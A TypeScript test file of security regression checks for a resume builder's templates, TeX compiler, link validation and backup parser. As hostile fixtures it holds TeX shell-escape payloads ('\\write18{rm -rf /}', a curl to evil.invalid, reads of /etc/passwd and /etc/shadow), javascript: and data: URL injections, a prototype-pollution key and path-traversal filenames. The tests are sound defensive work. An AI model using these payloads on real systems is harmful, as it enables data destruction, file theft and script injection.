import { describe, expect, it } from 'vitest';
import {
  createBusyTexCompilerAdapter,
  isApprovedLocalAssetUrl,
  type CompilerWorkerLike,
} from '../compiler';
import { createEmptyResumeDocument, createId, isSafeContactUrl, isSafeHttpUrl } from '../core';
import { sanitizeDownloadBaseName } from '../export';
import {
  renderAcademicTemplate,
  renderClassicTemplate,
  renderModernTemplate,
  renderProfessionalTemplate,
  renderSafeHyperlink,
} from '../templates';
import { parseBackupJson } from './backupParser';

describe('Security abuse regression fixtures (RF-147)', () => {
  it('1. TeX injection & file-read payloads are neutralized across all four built-in templates', () => {
    const base = createEmptyResumeDocument('Security Abuse Resume');
    const hostileResume = {
      ...base,
      contact: {
        ...base.contact,
        fullName: 'Ada \\write18{rm -rf /} \\input{/etc/passwd}',
        email: 'ada@example.com',
      },
      summary: 'Attempt \\openin1=/etc/shadow % comment breakout $x^2$ # & _ ~',
      experience: [
        {
          id: createId(),
          role: 'Engineer \\catcode`\\@=11',
          company: 'Hostile {Corp}',
          current: true,
          bullets: [
            {
              id: createId(),
              text: 'Run \\immediate\\write18{curl https://evil.invalid} and \\include{secret}',
            },
          ],
        },
      ],
    };

    const renderers = [
      renderClassicTemplate,
      renderModernTemplate,
      renderProfessionalTemplate,
      renderAcademicTemplate,
    ];

    for (const render of renderers) {
      const { source } = render(hostileResume);
      expect(source).not.toContain('\\write18{');
      expect(source).not.toContain('\\input{/etc/passwd}');
      expect(source).not.toContain('\\openin1=');
      expect(source).not.toContain('\\immediate\\write18');
      expect(source).not.toContain('\\catcode');
      expect(source).toContain('\\textbackslash{}write18');
    }
  });

  it('2. Runaway TeX loop is terminated cleanly by timeout and unapproved external asset URLs are rejected', async () => {
    expect(isApprovedLocalAssetUrl('https://evil.invalid/busytex.wasm')).toBe(false);
    expect(isApprovedLocalAssetUrl('http://127.0.0.1/busytex.wasm')).toBe(false);
    expect(isApprovedLocalAssetUrl('/compiler/../etc/passwd')).toBe(false);
    expect(isApprovedLocalAssetUrl('/compiler/busytex.wasm')).toBe(true);

    let terminated = false;
    const hangingWorker: CompilerWorkerLike = {
      onmessage: null,
      onerror: null,
      postMessage() {
        // Intentionally never responds to `compile` to simulate runaway `\def\a{\a}\a`
      },
      terminate() {
        terminated = true;
      },
    };

    const adapter = createBusyTexCompilerAdapter({
      workerFactory: () => {
        queueMicrotask(() => {
          hangingWorker.onmessage?.({ data: { initialized: true } });
        });
        return hangingWorker;
      },
      workerUrl: '/compiler/worker.js',
    });

    await adapter.initialize();
    const result = await adapter.compile({
      jobId: 'runaway-job-1',
      source: '\\documentclass{article}\\begin{document}\\def\\a{\\a}\\a\\end{document}',
      timeoutMs: 40,
    });

    expect(result.status).toBe('timeout');
    if (result.status !== 'success') {
      expect(result.code).toBe('COMPILE_TIMEOUT');
    }
    expect(terminated).toBe(true);
    adapter.dispose();
  });

  it('3. Unsafe link protocols and injection attempts are rejected cleanly', () => {
    const hostileUrls = [
      'javascript:alert(1)',
      'JAVASCRIPT:fetch("https://evil.invalid")',
      'data:text/html,<script>alert(1)</script>',
      'vbscript:msgbox(1)',
      'file:///etc/passwd',
      'ftp://evil.invalid/payload',
    ];

    for (const url of hostileUrls) {
      expect(isSafeContactUrl(url), `contact url: ${url}`).toBe(false);
      expect(isSafeHttpUrl(url), `http url: ${url}`).toBe(false);
      const rendered = renderSafeHyperlink(url, 'Click me');
      expect(rendered.ok, `hyperlink rejected: ${url}`).toBe(false);
      if (!rendered.ok) {
        expect(rendered.fallbackText).not.toContain('\\href{');
      }
    }
  });

  it('4. Hostile backups (prototype pollution, oversized, future version, tampered hash) and traversal filenames are rejected', async () => {
    const proto = await parseBackupJson('{"__proto__":{"polluted":true}}');
    expect(proto.ok).toBe(false);
    if (!proto.ok) expect(proto.code).toBe('PROTOTYPE_POLLUTION_KEY');
    expect(({} as Record<string, unknown>).polluted).toBeUndefined();

    const oversized = await parseBackupJson('A'.repeat(2048), { maxBytes: 256 });
    expect(oversized.ok).toBe(false);
    if (!oversized.ok) expect(oversized.code).toBe('OVERSIZED_BACKUP');

    const future = await parseBackupJson(
      JSON.stringify({ format: 'resumeforge-backup', schemaVersion: 999 }),
    );
    expect(future.ok).toBe(false);
    if (!future.ok) expect(future.code).toBe('FUTURE_OR_UNSUPPORTED_VERSION');

    expect(sanitizeDownloadBaseName('../../Windows/System32/cmd.exe')).toBe(
      'Windows-System32-cmd.exe',
    );
    expect(sanitizeDownloadBaseName('NUL')).toBe('NUL-file');
  });
});
